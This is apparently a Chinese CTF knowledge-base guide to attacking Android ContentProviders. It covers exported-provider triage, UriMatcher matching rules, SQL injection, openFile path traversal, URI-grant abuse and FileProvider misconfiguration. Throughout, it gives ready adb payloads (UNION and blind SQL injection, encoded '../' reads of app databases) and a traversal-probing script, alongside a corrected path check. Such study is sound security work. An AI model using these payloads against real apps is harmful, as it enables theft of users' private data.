---
title: "CTF Mobile - Android Content Provider 路径穿越与 SQL 注入"
categories: ["mobile"]
topics:
  - "exported provider 与 read/writePermission 判定"
  - "UriMatcher 的 # 与 * 匹配差异"
  - "query 的 projection/selection 注入面"
  - "openFile 路径拼接穿越与 canonical 校验"
  - "grantUriPermissions 与临时 URI 授权"
  - "call() 直连与 FileProvider 路径配置错误"
signals:
  - "AndroidManifest 的 <provider> 带 android:exported=\"true\" 或 android:grantUriPermissions=\"true\""
  - "aapt2 dump xmltree 输出里 authorities= 存在但同节点无 readPermission"
  - "adb shell content query --uri content://... 返回以 Row: 0 开头的数据行"
  - "代码里出现 db.rawQuery(\"SELECT ... WHERE \" + selection) 且未设 projectionMap"
  - "openFile 实现出现 new File(dir, uri.getLastPathSegment()) 且无 getCanonicalPath 校验"
  - "file_paths.xml 含 <root-path name=\"root\" path=\"/\"/> 或 path=\".\""
  - "logcat 出现 content://<authority>/ 或 SecurityException: Permission Denial: opening provider"
  - "classes.dex 的 strings 命中 sqlite_master、UNION SELECT、../ 拼接痕迹"
load_when: "目标 APK 含 ContentProvider 组件、需要判断能否跨应用读取私有数据或注入 SQL 时加载本文"
---

# CTF Mobile - Android Content Provider 路径穿越与 SQL 注入

> **适用版本**：Android 4.4–15（API 19–35）；provider 导出语义随 targetSdk 变化，Android 12/14 另有显式 exported 与动态注册要求
> **最后更新**：2026-12-13
> **覆盖**：导出判定、UriMatcher 匹配差异、SQL 注入面、openFile 穿越、临时 URI 授权、FileProvider 配置错误
> **参考**：Android Developers Content Provider 指南、UriMatcher/FileProvider API 文档、AOSP frameworks/base、OWASP MASTG

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判读：看到 X 说明 Y

- 看到 `<provider android:exported="true">` 且 manifest 里没有 `android:readPermission`：任意第三方应用可 `query`，直接按 `content://<authorities>/` 拼路径即可，无需任何权限。
- 看到 `android:exported="false"` 但 `android:grantUriPermissions="true"`：provider 本身不可直连，但只要应用在别处用 `FLAG_GRANT_READ_URI_PERMISSION` 把 URI 递出去，接收方就获得一次性读权限，走「找 Intent 泄漏点」而不是「硬连 provider」。
- 看到 `android:permission="X"` 而 `protectionLevel` 是 `normal`：任何应用 `uses-permission` 声明 X 就能拿到，等于没有防护；只有 `signature` 级别才真正拦住异签名应用。
- 看到 `query()` 里 `db.rawQuery("SELECT * FROM " + table + " WHERE " + selection, null)`：selection 是纯字符串拼接，存在 SQL 注入；`selectionArgs` 只保护值，不保护运算符与列名。
- 看到 `SQLiteQueryBuilder.setProjectionMap(...)`：projection 注入被列白名单挡住，但仍要测 `selection` 与 `sortOrder`，这两处从来不走 projectionMap。
- 看到 `openFile` 里 `new File(getContext().getFilesDir(), uri.getLastPathSegment())` 且没有 `getCanonicalPath()` 前缀比对：存在路径穿越，可用 `..` 段或末尾 `..` 跳出目录。
- 看到 `UriMatcher` 只注册了 `content://a/x/*` 而业务分支写的是 `content://a/x/#`：数字路径被 `*` 分支吞掉，常导致走到未鉴权的默认分支。
- 看到 `FileProvider` 的 `file_paths.xml` 里 `<root-path name="r" path="/"/>`：映射到设备根，`content://<auth>/r/data/data/<pkg>/databases/x.db` 可直读（仍受 SELinux 应用域限制，只能读本 uid 可读文件）。
- 看到 `<provider>` 的 `android:authorities` 是 `${applicationId}.provider` 这类可预测串：不用逆向即可拼出 URI，优先尝试 `content query`。
- 看到 `call()` 被重写且方法名是 `getFlag`、`exec`、`query` 一类：`ContentResolver.call` 直连，`adb shell content call` 可触发。
- 看到 `dumpsys activity providers` 中该 authority 后跟 `grantUriPermissions=true` 与 `exported=false`：说明题目预期是「绕授权」而非「直连」，去搜 `setData` + `addFlags` 的调用点。

### 决策：看到 X → 下一步做什么

- 看到 exported=true → 先 `adb shell content query --uri content://<auth>/` 枚举表，再按返回列名猜 `users`、`flag`、`secrets`。
- 看到 exported=false 且 grantUriPermissions=true → 用 `am start` 带上 `--grant-read-uri-permission` 打携带 URI 的入口 Activity，或找 `setResult` 回传 URI 的组件。
- 看到 `openFile` 有拼接 → 直接 `adb shell content read --uri content://<auth>/../../databases/app.db`，失败再用 URL 编码 `%2e%2e%2f`。
- 看到 `call()` 且参数是 Bundle → `content call --method <name> --arg <str> --extra <k>:<type>:<v>`，逐个类型试 `s`（String）、`i`（int）、`z`（boolean）。
- 看到 SQL 报错回显（`SQLiteException: no such column`）→ 用 `UNION SELECT` 对齐列数，先 `SELECT name FROM sqlite_master` 拿表结构。
- 看到 provider 需要 `signature` 权限 → 放弃直连，改打「同签名组件转发」「备份提取」「debuggable + run-as」三条侧路。
- 看到 `FileProvider` 且 exported=false → 找 `Intent` 里的 `content://` 分享链路，利用 `FLAG_GRANT_READ_URI_PERMISSION` 让受害应用自己把文件读出来。

### 补测清单（按序执行，命中即止）

1. `aapt2 dump xmltree app.apk --file AndroidManifest.xml | grep -A 12 provider`：拿到 authorities、exported、permission 三要素。
2. `adb shell dumpsys activity providers | grep -B 2 -A 6 <authority>`：确认运行时 exported 与 grantUriPermissions 的真实值。
3. `adb shell content query --uri content://<auth>/ --projection "*"`：能返回 `Row: N` 就说明读写面至少打开了读。
4. 对每个可疑路径试 `content read --uri content://<auth>/x`，观察是 `FileNotFoundException`（无穿越）还是 `Permission Denial`（被拦）还是返回字节（成功）。
5. `content query` 加 `--where "1=1"`、`--sort "1"`：任一报 `SQLiteException` 即确认存在拼接注入。
6. Frida hook `ContentProvider.query` 打印真实 SQL，从 SQL 反推表名与 flag 存放位置。

## 核心知识点

### 1. exported、readPermission、writePermission 的组合矩阵

- `<provider>` 的 `android:exported` 默认值取决于是否声明 intent-filter：无 filter 默认 false，有 filter 默认 true；API 31+ 带 filter 的组件必须显式声明，否则安装失败。
- `android:readPermission` 只约束读路径（`query`、`openFile` 读模式、`call` 的读语义），`android:writePermission` 约束 `insert/update/delete/openFile("w")`，两者可分别缺省。
- `android:permission` 是兜底写法，等价于同时设置 read 与 write；它被 readPermission/writePermission 覆盖，不会叠加。
- `protectionLevel` 决定绕过成本：`normal` 声明即得；`dangerous` 需运行时授权；`signature` 需同签名；`signatureOrSystem` 基本无解（除非系统应用）。
- `android:grantUriPermissions="true"` 打开 per-URI 授权通道，配合 `FLAG_GRANT_READ_URI_PERMISSION` 可让无权限进程读单个 URI。
- `pathPermission` 支持按路径前缀细分权限，典型配置错误是 `android:pathPrefix="/public"` 与实际路径 `/public_data` 不匹配，导致保护落空。
- `ContentResolver.acquireProvider` 在 AMS 侧统一鉴权：先看 exported，再看 readPermission，最后看 URI grant；`call()` 走同一条链路，不是免检后门。
- 一个 provider 可以在 `android:authorities` 里声明多个 authority（空格分隔），只要漏掉其中一个没配权限，就整条链路失守。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 完全裸奔 | exported=true 且无任何 permission 属性 | 直接 `content query` 拉全表 |
| 只读裸奔 | exported=true 且只有 writePermission | 读数据无需权限，`query` + `openFile` 读模式可用 |
| 权限可申请 | readPermission 且 protectionLevel=normal | 自建 APK 声明该权限后直连 |
| 授权通道 | exported=false 且 grantUriPermissions=true | 找 Intent 递 URI 的入口 |
| 同签名 | protectionLevel=signature | 查是否有同签名导出组件转发 |

### 2. UriMatcher 的 `#` 与 `*` 差异

- `UriMatcher.addURI(authority, path, code)` 中 `#` 匹配**纯数字**段（等价正则 `[0-9]+`），`*` 匹配**任意非空文本**段（等价 `[^/]+`），两者都不跨 `/`。
- 同一段同时能匹配 `#` 与 `*` 时，`#`（NUMBER 类型）优先级更高，这是 `match()` 内部的类型比较结果，不是注册顺序。
- `content://a/user/#` 匹配 `/user/123`，不匹配 `/user/admin`；后者落到 `NO_MATCH`（-1），若代码只写 `if (m == NO_MATCH) return null;` 还算安全，若 fallthrough 到默认分支就出问题。
- `content://a/*` 能匹配任意单段，包括 `/123`；开发者常以为 `*` 只匹配字母，于是把敏感路径放在 `*` 分支下。
- `Uri.getPathSegments()` 返回**已解码**的段，`content://a/u/%31%32%33` 会被解码成 `123` 从而命中 `#` 分支；用编码数字可绕过基于原始字符串的路径黑名单。
- `uri.getLastPathSegment()` 在多段路径下只取最后一段：`content://a/db/secret` 得到 `secret`，而 `content://a/db/../secret` 仍得到 `secret`，用它做文件名白名单会失效。
- 末尾 `..` 是经典盲点：`content://a/files/..` 的 `getLastPathSegment()` 返回 `..`，直接拼进路径就是父目录。
- `UriMatcher.match` 对 authority 大小写敏感（`Uri.getAuthority()` 原样比较），但 `adb shell content` 传参时不会自动小写，改大小写可测试是否有第二套匹配逻辑。

```bash
# 用 content 直接验证 matcher 分支：同一 provider 试数字与字符串
adb shell content query --uri content://com.t.provider/user/123
adb shell content query --uri content://com.t.provider/user/admin
adb shell content query --uri content://com.t.provider/user/%31%32%33
```

### 3. query 的 projection / selection / sortOrder 注入

- 四个可注入参数：`projection`（进 SELECT 列表）、`selection`（进 WHERE）、`selectionArgs`（只做值转义）、`sortOrder`（进 ORDER BY）。
- `projection` 与 `sortOrder` **无法**用 `?` 占位，只能拼字符串，因此是结构性注入点；`selectionArgs` 走 `SQLiteProgram.bindString`，安全。
- 典型缺陷：`db.rawQuery("SELECT * FROM t WHERE " + selection, null)`；正确写法是 `db.query("t", projection, selection, selectionArgs, null, null, sortOrder)` 且 `selection` 由代码生成、用户值只进 `selectionArgs`。
- `SQLiteQueryBuilder.setProjectionMap` 只白名单 projection 的列名，不校验 `selection`/`sortOrder`；看到它别以为已安全。
- 盲注通道：`sortOrder` 里放 `CASE WHEN (SELECT substr(flag,1,1) FROM s)='f' THEN 1 ELSE 2 END`，通过返回行序判断真假。
- 报错注入通道：`projection` 放 `(SELECT group_concat(name) FROM sqlite_master)`，列名不存在时会抛 `SQLiteException` 把子查询结果带进错误信息。
- UNION 注入要先对齐列数：`--projection` 拿不到列数时，用 `1=1) UNION SELECT 1,2,3--` 逐个加列直到不再报错。
- 注释符被过滤时换 `/* */`、`%0a` 换行；SQLite 里 `--` 后必须跟空白，`--x` 不构成注释。

```bash
# projection 注入：把 sqlite_master 当列名，观察报错是否回显表名
adb shell content query --uri content://com.t.provider/user \
  --projection "(SELECT group_concat(name) FROM sqlite_master)"
# selection 注入：绕开 where 条件
adb shell content query --uri content://com.t.provider/user \
  --where "1=1) UNION SELECT 1,flag,3 FROM secret--"
# sortOrder 布尔盲注
adb shell content query --uri content://com.t.provider/user \
  --sort "CASE WHEN (SELECT substr(flag,1,1) FROM secret)='f' THEN 1 ELSE 2 END"
```

### 4. openFile 的路径拼接与 canonical 校验缺失

- 外部入口不是 `ContentProvider.openFile` 本身，而是 `ContentResolver.openInputStream(uri)` / `openFileDescriptor`，shell 侧对应 `adb shell content read --uri`。
- `android.net.Uri` **不做**路径规范化：`Uri.parse("content://a/b/../c").getPath()` 原样返回 `/b/../c`，所以拿 `getPath()` 拼 `new File(root, path)` 必然可穿越。
- 安全写法只有一条：`File f = new File(root, rel); if (!f.getCanonicalPath().startsWith(root.getCanonicalPath() + File.separator)) throw new SecurityException();` 且必须先 `getCanonicalFile()` 再比。
- `startsWith` 不加分隔符会被前缀绕过：root 是 `/data/data/p` 时，`/data/data/p_evil` 也能通过字符串前缀判断。
- `openAssetFile` 多一个 `AssetFileDescriptor` 的 `startOffset/length` 参数，若把用户输入当 offset 用，可越界读同 asset 内其它资源。
- `openTypedAssetFile` 若不校验 `mimeType`，可用任意 MIME 触发 `openAssetFile` 分支，绕过只写在 `openFile` 里的检查。
- `mode` 参数同样可注入：传 `"rw"` 或 `"wt"` 可能让只读 provider 变成可写，`ParcelFileDescriptor.parseMode` 对非法值抛 `FileNotFoundException`，这个差异本身可用于探测实现。
- 目录穿越的目标通常是 `/data/data/<pkg>/databases/*.db`、`shared_prefs/*.xml`、`files/flag`，以及 `/data/local/tmp` 之外的只读系统文件。

```java
// 缺陷写法
File f = new File(getContext().getFilesDir(), uri.getLastPathSegment());
return ParcelFileDescriptor.open(f, ParcelFileDescriptor.MODE_READ_ONLY);

// 修复写法
File root = getContext().getFilesDir();
File f = new File(root, uri.getLastPathSegment()).getCanonicalFile();
if (!f.getPath().startsWith(root.getCanonicalPath() + File.separator)) {
    throw new SecurityException("path traversal");
}
```

### 5. grantUriPermissions 与 FLAG_GRANT_READ_URI_PERMISSION

- 授权粒度是「一个 URI × 一个目标包 × 一次读或写」，由 AMS 的 `UriPermissionOwner` 记账，进程退出或任务结束即回收。
- 触发方式只有两条：`Intent.addFlags(FLAG_GRANT_READ_URI_PERMISSION)` 且 `setData(uri)`；或 `ClipData` 携带 URI 并设同样的 flag。
- `FLAG_GRANT_PERSISTABLE_URI_PERMISSION` 配合 `ContentResolver.takePersistableUriPermission` 可长期持有，条件是 provider 的 `grantUriPermissions=true` 且未设置 `android:grantUriPermissions` 之外的限制。
- 危险模式是「隐式 Intent + grant flag」：Android 5.0 起系统会把 grant 限制在解析到的组件上，但 `PendingIntent` 转发的场景仍会把授权带给最终持有者。
- `PendingIntent.getActivity/getBroadcast/getService` 的 `FLAG_MUTABLE` 允许接收方改写 `data` 与 `clipData`，等于把「授权哪个 URI」的决定权交给攻击者。
- 临时授权读到的内容会绕过 readPermission，但**不会**绕过 SELinux 与文件 uid 权限，所以穿越到别的应用私有目录仍然失败。
- 检查是否真的拿到授权：`adb shell dumpsys activity uri-permissions` 能看到 `UriPermission{...}` 条目与目标包名。
- `Intent.setPackage` 会把授权限定到指定包；未设 package 的隐式 Intent 在解析后才绑定接收组件，授权对象随之确定，这解释了「同一个 Intent 被不同应用解析，权限归属却不同」的现象。

### 6. call() 直连与 FileProvider 配置错误

- `ContentProvider.call(method, arg, extras)` 与 `query` 共用 provider 获取流程，同样受 exported 与 readPermission 约束；它的风险在于**业务逻辑**：很多实现把 `extras.getString("sql")` 直接丢给 `rawQuery`。
- `adb shell content call --uri content://<auth> --method <name> --arg <str> --extra <k>:<type>:<v>` 是标准触发方式，type 取 `s`/`i`/`j`/`z`/`f`/`d`/`b`（byte[]）。
- `arg` 与 `extras` 都可能被实现当成文件路径、SQL、命令名，逐个替换比对返回差异是最快的定位手段。
- `FileProvider` 的路径映射由 `file_paths.xml` 决定：`<files-path>`→`getFilesDir()`、`<cache-path>`→`getCacheDir()`、`<external-path>`→外部存储根、`<root-path>`→`/`。
- `<root-path name="r" path="/"/>` 是最典型的配置错误，等于把设备根挂到 provider 下；`path="."` 等价于 `/`。
- `FileProvider` 官方实现（`SimplePathStrategy.getFileForUri`）会 `getCanonicalFile()` 并做前缀校验，抄它一半的自定义实现才是漏洞来源。
- `FileProvider` 默认 `exported=false` + `grantUriPermissions=true`，若有人为了「方便」改成 `exported=true` 且没加 permission，就变成任意读。
- `FileProvider.getUriForFile` 会校验文件是否落在配置的根内，抛 `IllegalArgumentException: Failed to find configured root` 即说明路径不在白名单，这个异常本身可作为探测配置边界的信号。

| FileProvider 标签 | 映射目录 | 典型误配后果 |
| --- | --- | --- |
| `<files-path>` | `getFilesDir()` | 正常，仅暴露 files/ |
| `<cache-path>` | `getCacheDir()` | 缓存里常有临时明文 token |
| `<external-path>` | `Environment.getExternalStorageDirectory()` | 暴露整张 SD 卡 |
| `<root-path>` | `/` | 暴露全盘可读文件 |

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/语义层（URI 权限模型与 `grantUriPermissions` 记账是否仍成立）｜L2 实现/库层（`UriMatcher`、`SQLiteQueryBuilder`、`FileProvider` 的版本行为）｜L3 工具/环境层（`content` 命令、分区存储、SELinux、drozer 的可用性）｜L4 题型/出题层（直连拉全表还是绕授权链）；L1 最稳，L3 随 Android 10/11 的存储与包可见性改动整体漂移。
- **L1｜URI 权限模型**：仍然成立。exported/readPermission/writePermission/pathPermission 四件套在 Android 16（API 36）语义未变，`grantUriPermissions` 仍按"一个 URI × 一个包 × 一次读写"记账，`dumpsys activity uri-permissions` 仍是唯一权威观测点；`call()` 与 `query` 共用同一条 AMS 鉴权链。
- **L2｜`UriMatcher` 的 `#` 与 `*`**：仍然成立。`#` 只匹配纯数字段、`*` 匹配任意非空段、同段时 `#` 优先的规则在 Android 14/15/16 未变；`Uri.getPathSegments()` 解码后命中 `#` 分支的绕过（`%31%32%33`）依然有效。
- **L2｜`openFile` 路径穿越**：条件可用。`Uri` 不做路径规范化这条没变，但 Android 10+ 分区存储与 SELinux 让穿越目标只剩本 uid 可读文件；即使 FileProvider 配了 `<root-path>`，读别的应用私有目录仍会 `Permission denied`，别把"配置越界"当成"数据可读"。
- **L2｜`query` 三参数注入**：仍然成立。projection/selection/sortOrder 无法用 `?` 占位的结构性缺陷与 SQLite 版本无关；Android 16 上 `--sort` 里的 `CASE WHEN` 布尔盲注仍成立，本文 Step 3 的 payload 可直接复用，先确认报错是否回显。
- **L2｜`ContentResolver.call()`**：条件可用。call 不绕过 exported 与 readPermission，`adb shell content call` 在 Android 14/15 上仍可用；但 `--extra` 的类型字母（s/i/j/z/f/d/b）必须与实现匹配，类型不符时多数实现静默返回 null。
- **L3｜`adb shell content query`**：仍然成立。shell uid 2000 在 Android 16 上仍可查 exported provider，`--projection/--where/--sort` 参数名未变；返回 `Row: 0` 且有列名才算通，`Unknown URL` 说明 authority 或 path 不对。
- **L3｜Android 11 的包可见性（`<queries>`）**：条件可用。API 30 起 `queryIntentActivities` 一类枚举受限，但按 authority 直连不受影响；脚本里别再依赖"列出所有 provider"的枚举思路，改成从 manifest 静态抄 authority 更可靠。
- **L3｜`FileProvider` 与 `file_paths.xml`**：条件可用。androidx FileProvider 官方实现带 canonical 校验，2023 年后常见误配从 `<root-path>` 转向 `path="."` 与 `<external-path>`；`getUriForFile` 抛 `IllegalArgumentException` 即可反推白名单边界，比读配置快。
- **L3｜`drozer` 的可用性**：窗口收窄。drozer 在 Android 12+ 上兼容性差、更新缓慢（以项目发布说明为准），2023 年后基本被 `adb shell content` 加 Frida 取代；只在老镜像上保留它作为枚举补充。
- **L4｜题型**：仍然成立但偏"授权链"。2023–2026 的 provider 题常把 exported 关掉、只留 `grantUriPermissions`，考的是从 Intent/PendingIntent 找 URI 泄漏点；死磕 `content query` 直连通常空手，先 `dumpsys activity providers` 看真实 exported 再分流。
- **验证**：`adb shell content query --uri content://<auth>/ --projection "*"` 返回 `Row:` 且 `dumpsys activity providers` 里该 authority 的 exported/permission 与静态分析一致，才算可达性判定成立；再对同一 URI 加 `--sort` 观察是否抛 `SQLiteException`，确认注入面不是偶然报错。

## 攻击链与解题流程

### Step 1：静态枚举 provider 与 authority

**目的**：在不动手连之前，先把 authority、exported、permission、grantUriPermissions 四要素拿全，决定走直连还是走授权链。  
**命令**：

```bash
aapt2 dump xmltree target.apk --file AndroidManifest.xml | grep -A 14 "<provider"
apkanalyzer manifest print target.apk | sed -n '/<provider/,/\/>/p'
```

**失败分支**：`aapt2` 报 `failed to load include path` 时改用 `apktool d -s target.apk` 直接读 `AndroidManifest.xml`；manifest 被混淆成二进制且 apktool 失败时，用 `jadx -d out target.apk` 从 `Resources` 侧交叉验证 authority 字符串。

### Step 2：确认运行时可达性

**目的**：静态 exported 可能与运行时不一致（动态 provider、多 authority），必须用系统视角复核，并区分「被拒」是权限问题还是组件不存在。  
**命令**：

```bash
adb shell dumpsys activity providers | grep -B 3 -A 8 "com.t.provider"
adb shell content query --uri content://com.t.provider/ ; echo "exit=$?"
```

**失败分支**：返回 `Permission Denial: opening provider ... requires ...` 说明 exported=false 或无权限，转 Step 5 的授权链；返回 `IllegalArgumentException: Unknown URI` 说明 authority 对但 path 不对，去 `strings` 里搜 `content://` 找真实路径。

### Step 3：探测数据面（query 注入或 openFile 穿越）

**目的**：在两条数据通道里选成本更低的一条，先用最小 payload 确认「有回显 / 有报错 / 有字节」，再谈提数据。  
**命令**：

```bash
adb shell content query --uri content://com.t.provider/user --where "1=1"
adb shell content query --uri content://com.t.provider/user \
  --projection "(SELECT group_concat(name) FROM sqlite_master)"
adb shell content read --uri content://com.t.provider/files/../../databases/app.db > app.db
```

**失败分支**：`--where` 被 `SQLiteQueryBuilder` 的 `selectionArgs` 吃掉时（报 `bind or column index out of range`），改用 `--sort` 盲注；`content read` 报 `FileNotFoundException` 时把 `../` 换成 `%2e%2e%2f` 或末尾 `..`。

### Step 4：把数据变成 flag

**目的**：从表结构或文件里定位 flag 的真实存放点，避免在海量列里瞎猜。  
**命令**：

```bash
sqlite3 app.db ".tables" "select * from secret;"
adb shell content query --uri content://com.t.provider/user --projection "flag" --where "id=1"
adb shell content read --uri content://com.t.provider/files/../shared_prefs/auth.xml
```

**失败分支**：数据库被 SQLCipher 加密（文件头不是 `SQLite format 3`）时，转去 `shared_prefs` 与 `files/` 找密钥；`content query` 只返回部分列时，用 `--projection "*"` 或逐列爆破。

### Step 5：权限受限时的绕行

**目的**：当 Step 2 就被拒时，不放弃 provider，而是利用临时授权或同 uid 上下文把访问权「借」过来。  
**命令**：

```bash
adb shell am start -n com.t.app/.ShareActivity -d "content://com.t.provider/secret" \
  --grant-read-uri-permission
adb shell run-as com.t.app content query --uri content://com.t.provider/secret
adb shell content call --uri content://com.t.provider --method getFlag --arg admin
```

**失败分支**：`am start` 报 `Permission Denial: starting Intent` 说明入口 Activity 也不导出，改从 `PendingIntent` 或 `BroadcastReceiver` 侧找转发点；`run-as` 报 `package not debuggable` 时，只能走备份（`adb backup`）或 root 直读 `/data/data`。

## 常见变体与绕过

- **多 authority 漏配**：`android:authorities="a;b"` 或空格分隔时只给其中一个配了 permission；判据是 `dumpsys activity providers` 里同一 provider 出现两条 authority，其中一条无 permission 字段。
- **pathPermission 前缀错位**：`pathPrefix="/pub"` 而实际路径是 `/public`，保护失效；判据是用 `/pub` 与 `/public` 分别请求，返回内容一致即前缀未生效。
- **编码穿越**：`../` 被黑名单拦时用 `%2e%2e%2f`、`..%2f`、`%252e%252e%252f`（双重编码）；判据是同一目标路径三种写法只有一种返回字节。
- **末尾 `..` 绕过 `getLastPathSegment`**：`content://a/files/..` 的 last segment 是 `..`；判据是请求返回目录而非文件（`Is a directory` 或读到相邻文件）。
- **SQL 注释变体**：`--` 被过滤时用 `/* */`、`%0a`、`;`；判据是加上注释后原本报语法错的 payload 变成正常返回。
- **projectionMap 绕过**：`setProjectionMap` 只白名单常规列，但 `count(*)`、`sqlite_version()` 一类聚合函数常被漏掉；判据是 `--projection "count(*)"` 返回单行数字。
- **只读 provider 写穿**：`openFile(uri, "w")` 未校验 mode，或 `insert` 未校验 writePermission；判据是 `content insert` 返回新 URI 而不是 `SecurityException`。
- **FileProvider 的 `path="."`**：等价根路径，`content://auth/r/../shared_prefs/x.xml` 可读；判据是 `file_paths.xml` 中 path 为 `.` 或 `/`。
- **call 的 Bundle 类型混淆**：实现用 `extras.getString` 而攻击者传 `getInt`，触发 `ClassCastException` 说明未做类型校验，可继续试 `getSerializable` 反序列化。
- **grant 转发链**：入口 Activity 把收到的 URI 再 `startActivity` 出去且保留 flag；判据是 `dumpsys activity uri-permissions` 中目标包名是攻击者可控的组件。
- **`content://` 大小写**：authority 大小写敏感但部分实现 `equalsIgnoreCase`；判据是改大小写后仍返回数据，说明有第二套匹配逻辑。
- **`/` 结尾差异**：`content://a/table/` 与 `content://a/table` 在 matcher 里可能命中不同分支；判据是加不加斜杠返回的列数不同。

## 工具与脚本模板

- `aapt2 dump xmltree app.apk --file AndroidManifest.xml`：不反编译直接看 provider 节点全部属性，最快的静态入口。
- `apkanalyzer manifest print app.apk`：输出可读 XML，配合 `grep -A` 定位 `<provider>`。
- `apktool d -s app.apk`：保留 dex 只反编译资源，用于读 `res/xml/file_paths.xml`。
- `jadx -d out app.apk`：反编译到 Java，搜 `extends ContentProvider`、`openFile`、`rawQuery` 三个关键词定位实现。
- `adb shell content query --uri <uri> --projection <p> --where <w> --sort <s>`：四个参数分别对应四个注入面，逐参数单测。
- `adb shell content read --uri <uri>`：直接走 `openInputStream`，验证 `openFile` 穿越的唯一命令。
- `adb shell content call --uri <uri> --method <m> --arg <a> --extra k:s:v`：触发 `call()` 重写方法。
- `adb shell dumpsys activity providers`：运行时 authority、exported、grantUriPermissions 的真实来源。
- `adb shell dumpsys activity uri-permissions`：确认临时授权是否真的下发给了目标包。
- `drozer`：`run app.provider.info -a <pkg>`、`run app.provider.finduri <pkg>`、`run app.provider.query <uri>` 一条龙。
- `frida -U -f <pkg> -l hook_cp.js`：hook `ContentProvider.query/openFile/call`，看真实 SQL 与文件路径。
- `sqlite3 app.db ".schema"`：拿到 provider 落盘的库后直接看表结构，比盲注快一个数量级。

```python
# 依赖：adb 在 PATH；python3 标准库。用途：枚举 provider 并对每个路径做穿越探测
import subprocess

AUTH = "com.t.provider"
PATHS = ["/", "/user", "/files", "/files/..", "/files/../../databases/app.db"]

def sh(cmd):
    r = subprocess.run(["adb", "shell"] + cmd, capture_output=True, text=True)
    return (r.stdout + r.stderr).strip()

for p in PATHS:
    uri = f"content://{AUTH}{p}"
    out = sh(["content", "query", "--uri", uri])
    print(f"[query] {uri} -> {out[:200] or '(empty)'}")
    out = sh(["content", "read", "--uri", uri])
    print(f"[read ] {uri} -> {out[:80] or '(empty)'}")
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `content query` 报 `Unknown URL content://...` | authority 拼错或路径前缀不在 matcher 中 | 从 `strings` 与 `dumpsys` 双向核对 authority，路径按 `UriMatcher.addURI` 的字符串重放 |
| 返回 `Row: 0` 后面没有列 | provider 只实现了 `getType` 未实现 `query`，或走了 `call` 分支 | 改用 `content call`，或 hook `query` 看是否直接抛 `UnsupportedOperationException` |
| `openFile` 一直 `Permission Denial` | 该 URI 未命中 `grantUriPermissions` 且 exported=false | 换 `run-as`（debuggable）或找 `Intent` 授权链，不要在穿越 payload 上死磕 |
| `..` 被规范化掉 | 用的是 `Uri.getPath()` 之外的 API 或框架层做了 normalize | 换 `%2e%2e` 编码、末尾 `..`、`....//` 双写三种形式重试 |
| SQL 注入报 `near "1": syntax error` | 注入点实际在 `sortOrder` 或 `projection` 而非 `selection` | 逐参数隔离测试，一次只改一个参数 |
| `UNION` 列数不匹配 | 原查询列数未知且 `projection` 被投影表限制 | 用 `--projection "*"` 先确定列数，再从 1 列开始递增 |
| `FileProvider` 读到空文件 | 目标文件被 SELinux 域限制（app 只能读自己 uid 的文件） | 目标改为本应用私有目录或 `/data/local/tmp` 下可读文件 |

- 验证：`content query` 返回的列名与 `sqlite3 .schema` 一致，才算确认注入点命中的是同一张表。
- 验证：`dumpsys activity uri-permissions` 中出现目标包名的 `UriPermission` 条目，才算真的拿到了临时授权。
- 验证：穿越 payload 返回的字节以 `SQLite format 3\0` 开头，才算读到了数据库而不是错误页。
- 验证：`content read` 读出的文件长度与 `run-as ls -l` 的结果一致，才算排除截断。
- 验证：`content call` 的返回 `Bundle` 里 `getString` 能取到值与 payload 对应，才算命中 `call` 分支。
- 验证：改一个字节的 payload 后返回随之变化（布尔盲注的真/假分支行序不同），才算注入可控而非偶然报错。

## 进阶方向

- 用 Frida 在 `SQLiteDatabase.rawQueryWithFactory` 上下断点，把 provider 的每条 SQL 落盘，反推真实表结构与 flag 位置，替代盲注。
- 研究 `ContentProviderOperation` 批量提交（`applyBatch`）的鉴权粒度：单条 URI 授权是否能覆盖 batch 内其它 URI，做一组对照实验。
- 对 `grantUriPermissions` 的 per-URI 授权做时序实验：授权在目标进程死亡后是否立即回收，用 `dumpsys` 采样验证。
- 复现 Android 12 的 `exported` 强制声明对老 APK 的影响：把 targetSdk 从 30 改到 31 重打包，记录安装失败的具体错误码。
- 测试 `openTypedAssetFile` 的 MIME 混淆：同一 URI 传不同 `mimeType` 是否会走到不同的 `openAssetFile` 实现分支。
- 在 Android 14 上复测 `content` 命令对 non-exported provider 的行为差异，确认 shell uid 的边界是否变化。
- 把 provider 的 `call()` 当 RPC 面审计：枚举所有 method 字符串（`strings` + jadx），逐个构造 Bundle 观察副作用。

## 参考来源

- Android Developers：Content Provider 基础与创建指南，https://developer.android.com/guide/topics/providers/content-provider-basics （访问于 2026-12-13）
- Android Developers：`ContentProvider` API 参考（query/openFile/call 语义），https://developer.android.com/reference/android/content/ContentProvider （访问于 2026-12-13）
- Android Developers：`UriMatcher` API 参考（`#` 与 `*` 匹配规则），https://developer.android.com/reference/android/content/UriMatcher （访问于 2026-12-13）
- Android Developers：`FileProvider` 参考与 `<paths>` 标签说明，https://developer.android.com/reference/androidx/core/content/FileProvider （访问于 2026-12-13）
- Android Developers：`<provider>` manifest 元素（exported/permission/grantUriPermissions），https://developer.android.com/guide/topics/manifest/provider-element （访问于 2026-12-13）
- Android Developers：`ContentResolver` 参考（call/openInputStream/临时授权），https://developer.android.com/reference/android/content/ContentResolver （访问于 2026-12-13）
- AOSP 源码：`frameworks/base/core/java/android/content/UriMatcher.java` 与 `ActivityManagerService` 的 provider 鉴权路径，https://android.googlesource.com/platform/frameworks/base/ （访问于 2026-12-13）
- OWASP MASTG：Android 平台测试指南（Content Provider 测试章节），https://mas.owasp.org/MASTG/ （访问于 2026-12-13）
